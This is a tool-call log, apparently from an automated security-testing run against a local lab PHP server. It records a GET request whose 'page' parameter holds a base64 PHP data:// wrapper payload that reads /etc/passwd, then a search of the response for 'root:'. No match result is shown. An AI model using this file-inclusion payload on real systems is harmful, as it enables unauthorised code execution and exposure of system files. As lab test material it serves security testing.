# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: page_data_wrapper_test
- **Call ID**: 3ELkd8C88rWPDayZKmP3LPaMN82

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: page=data://text/plain;base64,PD9waHAgZWNobyBmaWxlX2dldF9jb250ZW50cygnL2V0Yy9wYXNzd2QnKTsgPz4=
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/index.php)
[info] request packet (288 bytes):
GET /index.php?page=data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD9waHAgZWNobyBmaWxlX2dldF9jb250ZW50cygnL2V0Yy9wYXNzd2QnKTsgPz4%3D HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 151ns, connect: 145.967µs, server: 923.571µs, total: 1.445788ms
[info] response: HTTP/1.1 200 OK (body size: 9430)
[info] request packet [size:288] saved to /home/djx/yakit-projects/temp/http-request-825885068.txt
[info] response packet [size:9610] saved to /home/djx/yakit-projects/temp/http-response-2395471618.txt
[info] response packet too large (9610 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
